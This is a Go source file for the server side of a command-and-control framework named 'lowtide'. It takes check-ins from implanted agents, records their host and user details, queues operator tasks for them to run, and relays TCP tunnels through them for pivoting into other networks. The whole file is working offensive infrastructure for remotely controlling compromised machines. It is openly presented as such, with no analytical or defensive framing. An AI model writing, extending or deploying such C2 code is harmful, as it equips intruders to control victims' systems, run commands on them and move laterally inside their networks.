// Package server implements the lowtide C2 server: an encrypted beacon
// endpoint for agents, an encrypted operator API for the console, a task
// queue with long-poll delivery, and TCP tunnel multiplexing for pivoting.
package server

import (
	"crypto/rand"
	"crypto/subtle"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"os"
	"sort"
	"strings"
	"sync"
	"time"

	"github.com/mrofcodyx/lowtide/internal/proto"
)

type Config struct {
	Listen    string
	Key       proto.Key
	OpToken   string
	AuditPath string
	TLSCert   string
	TLSKey    string
}

type Server struct {
	cfg    Config
	log    *slog.Logger
	mux    *http.ServeMux
	mu     sync.Mutex
	agents map[string]*agentState
	amux   sync.Mutex
	audit  *os.File
}

type agentState struct {
	mu      sync.Mutex
	b       proto.Beacon
	first   time.Time
	last    time.Time
	tasks   []proto.Task
	notify  chan struct{}
	results map[string]proto.Result
	waiters map[string]chan proto.Result
	tunnels map[string]*tunnel
}

type frame struct {
	data []byte
	eof  bool
	err  string
}

type tunnel struct {
	id      string
	agentID string
	host    string
	port    int
	toAgent chan frame
	toOp    chan frame
	done    chan struct{}
	once    sync.Once
}

func (t *tunnel) close() {
	t.once.Do(func() { close(t.done) })
}

func New(cfg Config) *Server {
	s := &Server{
		cfg:    cfg,
		log:    slog.New(slog.NewTextHandler(os.Stderr, &slog.HandlerOptions{Level: slog.LevelInfo})),
		mux:    http.NewServeMux(),
		agents: map[string]*agentState{},
	}
	if cfg.AuditPath != "" {
		f, err := os.OpenFile(cfg.AuditPath, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o600)
		if err != nil {
			s.log.Error("audit file", "err", err)
		} else {
			s.audit = f
		}
	}
	s.mux.HandleFunc("/healthz", func(w http.ResponseWriter, r *http.Request) {
		io.WriteString(w, "ok\n")
	})
	s.mux.HandleFunc("/v1/agent/beacon", s.handleBeacon)
	s.mux.HandleFunc("/v1/agent/tunnel/up", s.handleAgentUp)
	s.mux.HandleFunc("/v1/agent/tunnel/down", s.handleAgentDown)
	s.mux.HandleFunc("/v1/op/agents", s.handleOpAgents)
	s.mux.HandleFunc("/v1/op/task", s.handleOpTask)
	s.mux.HandleFunc("/v1/op/result", s.handleOpResult)
	s.mux.HandleFunc("/v1/op/tunnel/open", s.handleOpTunnelOpen)
	s.mux.HandleFunc("/v1/op/tunnel/send", s.handleOpTunnelSend)
	s.mux.HandleFunc("/v1/op/tunnel/recv", s.handleOpTunnelRecv)
	s.mux.HandleFunc("/v1/op/tunnel/close", s.handleOpTunnelClose)
	return s
}

// Run blocks serving HTTP(S) until the listener fails.
func (s *Server) Run() error {
	srv := &http.Server{
		Addr:              s.cfg.Listen,
		Handler:           s.mux,
		ReadHeaderTimeout: 10 * time.Second,
		IdleTimeout:       120 * time.Second,
	}
	if s.cfg.TLSCert != "" && s.cfg.TLSKey != "" {
		s.log.Info("listening", "addr", s.cfg.Listen, "tls", true)
		return srv.ListenAndServeTLS(s.cfg.TLSCert, s.cfg.TLSKey)
	}
	s.log.Info("listening", "addr", s.cfg.Listen, "tls", false)
	return srv.ListenAndServe()
}

// --- helpers ---

func randID() string {
	b := make([]byte, 8)
	rand.Read(b)
	return hex.EncodeToString(b)
}

func parseWait(s string, def time.Duration) time.Duration {
	if s == "" {
		return def
	}
	d, err := time.ParseDuration(s)
	if err != nil || d <= 0 {
		return def
	}
	if d > 120*time.Second {
		d = 120 * time.Second
	}
	return d
}

func readAll(r *http.Request) ([]byte, error) {
	return io.ReadAll(io.LimitReader(r.Body, 64<<20))
}

func (s *Server) writeSealed(w http.ResponseWriter, label string, v any) {
	b, err := proto.Seal(s.cfg.Key, label, v)
	if err != nil {
		http.Error(w, "seal error", http.StatusInternalServerError)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	w.Write(b)
}

func (s *Server) readSealed(r *http.Request, label string, out any) error {
	body, err := readAll(r)
	if err != nil {
		return err
	}
	return proto.Open(s.cfg.Key, label, body, out)
}

func (s *Server) opAuthorized(r *http.Request) bool {
	if s.cfg.OpToken == "" {
		return true
	}
	got := strings.TrimPrefix(r.Header.Get("Authorization"), "Bearer ")
	return subtle.ConstantTimeCompare([]byte(got), []byte(s.cfg.OpToken)) == 1
}

func (s *Server) writeOp(w http.ResponseWriter, r *http.Request, v any) {
	s.writeSealed(w, "op", v)
}

func (s *Server) readOp(w http.ResponseWriter, r *http.Request, out any) bool {
	if !s.opAuthorized(r) {
		s.event("auth_fail", map[string]any{"endpoint": r.URL.Path, "why": "operator token"})
		http.Error(w, "forbidden", http.StatusForbidden)
		return false
	}
	if err := s.readSealed(r, "op", out); err != nil {
		s.event("auth_fail", map[string]any{"endpoint": r.URL.Path, "why": err.Error()})
		http.Error(w, "forbidden", http.StatusForbidden)
		return false
	}
	return true
}

func (s *Server) event(name string, fields map[string]any) {
	if s.audit == nil {
		return
	}
	rec := map[string]any{"ts": time.Now().UTC().Format(time.RFC3339Nano), "event": name}
	for k, v := range fields {
		rec[k] = v
	}
	b, err := json.Marshal(rec)
	if err != nil {
		return
	}
	s.amux.Lock()
	s.audit.Write(append(b, '\n'))
	s.amux.Unlock()
}

// --- agent registry ---

func (s *Server) getOrCreateAgent(b proto.Beacon) *agentState {
	s.mu.Lock()
	defer s.mu.Unlock()
	ag, ok := s.agents[b.AgentID]
	if !ok {
		now := time.Now()
		ag = &agentState{
			first:   now,
			notify:  make(chan struct{}, 1),
			results: map[string]proto.Result{},
			waiters: map[string]chan proto.Result{},
			tunnels: map[string]*tunnel{},
		}
		s.agents[b.AgentID] = ag
		s.event("agent_new", map[string]any{"agent": b.AgentID, "hostname": b.Hostname, "user": b.User, "addr": b.OS + "/" + b.Arch})
		s.log.Info("new agent", "id", b.AgentID, "host", b.Hostname, "user", b.User)
	}
	return ag
}

func (s *Server) findAgent(id string) *agentState {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.agents[id]
}

func (s *Server) pushTask(agentID string, t proto.Task) error {
	ag := s.findAgent(agentID)
	if ag == nil {
		return fmt.Errorf("unknown agent %q", agentID)
	}
	ag.mu.Lock()
	ag.tasks = append(ag.tasks, t)
	ag.mu.Unlock()
	select {
	case ag.notify <- struct{}{}:
	default:
	}
	return nil
}

// --- agent endpoints ---

func (s *Server) handleBeacon(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method", http.StatusMethodNotAllowed)
		return
	}
	var req proto.BeaconReq
	if err := s.readSealed(r, "a2s", &req); err != nil {
		s.event("auth_fail", map[string]any{"endpoint": "beacon", "why": err.Error()})
		http.Error(w, "forbidden", http.StatusForbidden)
		return
	}
	if req.Beacon.AgentID == "" {
		http.Error(w, "no agent id", http.StatusBadRequest)
		return
	}
	ag := s.getOrCreateAgent(req.Beacon)
	ag.mu.Lock()
	ag.b = req.Beacon
	ag.last = time.Now()
	for _, res := range req.Results {
		if ch, ok := ag.waiters[res.TaskID]; ok {
			delete(ag.waiters, res.TaskID)
			ch <- res
		} else {
			ag.results[res.TaskID] = res
		}
	}
	ag.mu.Unlock()
	for _, res := range req.Results {
		status := "ok"
		if !res.OK {
			status = "error"
		}
		s.event("result", map[string]any{"agent": req.Beacon.AgentID, "task": res.TaskID, "status": status})
	}

	wait := parseWait(req.Wait, 20*time.Second)
	timer := time.NewTimer(wait)
	defer timer.Stop()
	for {
		ag.mu.Lock()
		if len(ag.tasks) > 0 {
			n := len(ag.tasks)
			if n > 16 {
				n = 16
			}
			batch := append([]proto.Task(nil), ag.tasks[:n]...)
			ag.tasks = ag.tasks[n:]
			ag.mu.Unlock()
			s.writeSealed(w, "s2a", proto.BeaconResp{Tasks: batch})
			return
		}
		ch := ag.notify
		ag.mu.Unlock()
		select {
		case <-ch:
		case <-timer.C:
			s.writeSealed(w, "s2a", proto.BeaconResp{})
			return
		case <-r.Context().Done():
			return
		}
	}
}

func (s *Server) tunnelFor(agentID, tunnelID string) *tunnel {
	ag := s.findAgent(agentID)
	if ag == nil {
		return nil
	}
	ag.mu.Lock()
	defer ag.mu.Unlock()
	return ag.tunnels[tunnelID]
}

func (s *Server) dropTunnel(agentID, tunnelID string) {
	ag := s.findAgent(agentID)
	if ag == nil {
		return
	}
	ag.mu.Lock()
	t := ag.tunnels[tunnelID]
	delete(ag.tunnels, tunnelID)
	ag.mu.Unlock()
	if t != nil {
		t.close()
	}
}

func (s *Server) handleAgentUp(w http.ResponseWriter, r *http.Request) {
	var msg proto.TMsg
	if err := s.readSealed(r, "a2s", &msg); err != nil {
		http.Error(w, "forbidden", http.StatusForbidden)
		return
	}
	t := s.tunnelFor(msg.AgentID, msg.TunnelID)
	if t == nil {
		s.writeSealed(w, "s2a", proto.Ack{OK: false, Error: "unknown tunnel"})
		return
	}
	f := frame{err: msg.Err, eof: msg.EOF}
	if msg.Data != "" {
		b, err := base64.StdEncoding.DecodeString(msg.Data)
		if err != nil {
			s.writeSealed(w, "s2a", proto.Ack{OK: false, Error: "bad base64"})
			return
		}
		f.data = b
	}
	select {
	case t.toOp <- f:
		s.writeSealed(w, "s2a", proto.Ack{OK: true})
	case <-t.done:
		s.writeSealed(w, "s2a", proto.Ack{OK: false, Error: "closed"})
	case <-time.After(30 * time.Second):
		s.writeSealed(w, "s2a", proto.Ack{OK: false, Error: "tunnel busy"})
	case <-r.Context().Done():
	}
}

func (s *Server) handleAgentDown(w http.ResponseWriter, r *http.Request) {
	var msg proto.TMsg
	if err := s.readSealed(r, "a2s", &msg); err != nil {
		http.Error(w, "forbidden", http.StatusForbidden)
		return
	}
	t := s.tunnelFor(msg.AgentID, msg.TunnelID)
	if t == nil {
		s.writeSealed(w, "s2a", proto.TMsg{TunnelID: msg.TunnelID, Err: "unknown tunnel"})
		return
	}
	timer := time.NewTimer(parseWait(msg.Wait, 20*time.Second))
	defer timer.Stop()
	select {
	case f := <-t.toAgent:
		out := proto.TMsg{TunnelID: msg.TunnelID, EOF: f.eof, Err: f.err}
		if len(f.data) > 0 {
			out.Data = base64.StdEncoding.EncodeToString(f.data)
		}
		s.writeSealed(w, "s2a", out)
	case <-t.done:
		s.writeSealed(w, "s2a", proto.TMsg{TunnelID: msg.TunnelID, Err: "closed"})
	case <-timer.C:
		s.writeSealed(w, "s2a", proto.TMsg{TunnelID: msg.TunnelID})
	case <-r.Context().Done():
	}
}

// --- operator endpoints ---

func (s *Server) handleOpAgents(w http.ResponseWriter, r *http.Request) {
	var req struct{}
	if !s.readOp(w, r, &req) {
		return
	}
	now := time.Now()
	s.mu.Lock()
	list := make([]proto.AgentSummary, 0, len(s.agents))
	for id, ag := range s.agents {
		ag.mu.Lock()
		sum := proto.AgentSummary{
			ID: id, Hostname: ag.b.Hostname, User: ag.b.User, UID: ag.b.UID,
			OS: ag.b.OS, Arch: ag.b.Arch, Kernel: ag.b.Kernel, PID: ag.b.PID,
			First: ag.first, Last: ag.last,
			Online:  now.Sub(ag.last) < 60*time.Second,
			Tasks:   len(ag.tasks),
			Tunnels: len(ag.tunnels),
		}
		ag.mu.Unlock()
		list = append(list, sum)
	}
	s.mu.Unlock()
	sort.Slice(list, func(i, j int) bool { return list[i].ID < list[j].ID })
	s.writeOp(w, r, proto.OpAgents{Agents: list})
}

func (s *Server) handleOpTask(w http.ResponseWriter, r *http.Request) {
	var req proto.OpTaskReq
	if !s.readOp(w, r, &req) {
		return
	}
	t := proto.Task{ID: randID(), Type: req.Type, Args: req.Args}
	if err := s.pushTask(req.AgentID, t); err != nil {
		s.writeOp(w, r, proto.OpTaskResp{Error: err.Error()})
		return
	}
	s.event("task", map[string]any{"agent": req.AgentID, "task": t.ID, "type": req.Type})
	s.log.Info("task queued", "agent", req.AgentID, "id", t.ID, "type", req.Type)
	s.writeOp(w, r, proto.OpTaskResp{TaskID: t.ID})
}

func (s *Server) handleOpResult(w http.ResponseWriter, r *http.Request) {
	var req proto.OpResultReq
	if !s.readOp(w, r, &req) {
		return
	}
	ag := s.findAgent(req.AgentID)
	if ag == nil {
		s.writeOp(w, r, proto.OpResultResp{Error: "unknown agent"})
		return
	}
	ag.mu.Lock()
	if res, ok := ag.results[req.TaskID]; ok {
		delete(ag.results, req.TaskID)
		ag.mu.Unlock()
		s.writeOp(w, r, proto.OpResultResp{Found: true, Result: res})
		return
	}
	ch := make(chan proto.Result, 1)
	ag.waiters[req.TaskID] = ch
	ag.mu.Unlock()

	timer := time.NewTimer(parseWait(req.Wait, 60*time.Second))
	defer timer.Stop()
	select {
	case res := <-ch:
		s.writeOp(w, r, proto.OpResultResp{Found: true, Result: res})
	case <-timer.C:
		ag.mu.Lock()
		_, still := ag.waiters[req.TaskID]
		if still {
			delete(ag.waiters, req.TaskID)
			ag.mu.Unlock()
			s.writeOp(w, r, proto.OpResultResp{Error: "timeout waiting for agent"})
			return
		}
		ag.mu.Unlock()
		res := <-ch
		s.writeOp(w, r, proto.OpResultResp{Found: true, Result: res})
	case <-r.Context().Done():
		ag.mu.Lock()
		delete(ag.waiters, req.TaskID)
		ag.mu.Unlock()
	}
}

func (s *Server) handleOpTunnelOpen(w http.ResponseWriter, r *http.Request) {
	var req proto.OpTunnelOpenReq
	if !s.readOp(w, r, &req) {
		return
	}
	ag := s.findAgent(req.AgentID)
	if ag == nil {
		s.writeOp(w, r, proto.OpTunnelOpenResp{Error: "unknown agent"})
		return
	}
	if req.Host == "" || req.Port < 1 || req.Port > 65535 {
		s.writeOp(w, r, proto.OpTunnelOpenResp{Error: "bad target"})
		return
	}
	t := &tunnel{
		id: randID(), agentID: req.AgentID, host: req.Host, port: req.Port,
		toAgent: make(chan frame, 32), toOp: make(chan frame, 64),
		done: make(chan struct{}),
	}
	ag.mu.Lock()
	ag.tunnels[t.id] = t
	ag.mu.Unlock()
	task := proto.Task{ID: randID(), Type: "tunnel_open", Args: map[string]any{
		"tunnel_id": t.id, "host": req.Host, "port": float64(req.Port),
	}}
	if err := s.pushTask(req.AgentID, task); err != nil {
		s.dropTunnel(req.AgentID, t.id)
		s.writeOp(w, r, proto.OpTunnelOpenResp{Error: err.Error()})
		return
	}
	s.event("tunnel_open", map[string]any{"agent": req.AgentID, "tunnel": t.id, "target": fmt.Sprintf("%s:%d", req.Host, req.Port)})
	s.writeOp(w, r, proto.OpTunnelOpenResp{TunnelID: t.id})
}

func (s *Server) opTunnel(r *http.Request, agentID string) *tunnel {
	// operator endpoints address tunnels by id alone; find across agents
	s.mu.Lock()
	defer s.mu.Unlock()
	for _, ag := range s.agents {
		ag.mu.Lock()
		t := ag.tunnels[agentID]
		ag.mu.Unlock()
		if t != nil {
			return t
		}
	}
	return nil
}

func (s *Server) handleOpTunnelSend(w http.ResponseWriter, r *http.Request) {
	var msg proto.TMsg
	if !s.readOp(w, r, &msg) {
		return
	}
	t := s.opTunnel(r, msg.TunnelID)
	if t == nil {
		s.writeOp(w, r, proto.Ack{OK: false, Error: "unknown tunnel"})
		return
	}
	f := frame{eof: msg.EOF, err: msg.Err}
	if msg.Data != "" {
		b, err := base64.StdEncoding.DecodeString(msg.Data)
		if err != nil {
			s.writeOp(w, r, proto.Ack{OK: false, Error: "bad base64"})
			return
		}
		f.data = b
	}
	select {
	case t.toAgent <- f:
		s.writeOp(w, r, proto.Ack{OK: true})
	case <-t.done:
		s.writeOp(w, r, proto.Ack{OK: false, Error: "closed"})
	case <-time.After(20 * time.Second):
		s.writeOp(w, r, proto.Ack{OK: false, Error: "tunnel busy"})
	case <-r.Context().Done():
	}
}

func (s *Server) handleOpTunnelRecv(w http.ResponseWriter, r *http.Request) {
	var msg proto.TMsg
	if !s.readOp(w, r, &msg) {
		return
	}
	t := s.opTunnel(r, msg.TunnelID)
	if t == nil {
		s.writeOp(w, r, proto.TMsg{TunnelID: msg.TunnelID, Err: "unknown tunnel"})
		return
	}
	timer := time.NewTimer(parseWait(msg.Wait, 25*time.Second))
	defer timer.Stop()
	select {
	case f := <-t.toOp:
		out := proto.TMsg{TunnelID: msg.TunnelID, EOF: f.eof, Err: f.err}
		if len(f.data) > 0 {
			out.Data = base64.StdEncoding.EncodeToString(f.data)
		}
		s.writeOp(w, r, out)
	case <-t.done:
		s.dropTunnel(t.agentID, t.id)
		s.writeOp(w, r, proto.TMsg{TunnelID: msg.TunnelID, Err: "closed"})
	case <-timer.C:
		s.writeOp(w, r, proto.TMsg{TunnelID: msg.TunnelID})
	case <-r.Context().Done():
	}
}

func (s *Server) handleOpTunnelClose(w http.ResponseWriter, r *http.Request) {
	var req proto.OpTunnelCloseReq
	if !s.readOp(w, r, &req) {
		return
	}
	t := s.opTunnel(r, req.TunnelID)
	if t == nil {
		s.writeOp(w, r, proto.Ack{OK: true})
		return
	}
	s.dropTunnel(t.agentID, t.id)
	s.writeOp(w, r, proto.Ack{OK: true})
}
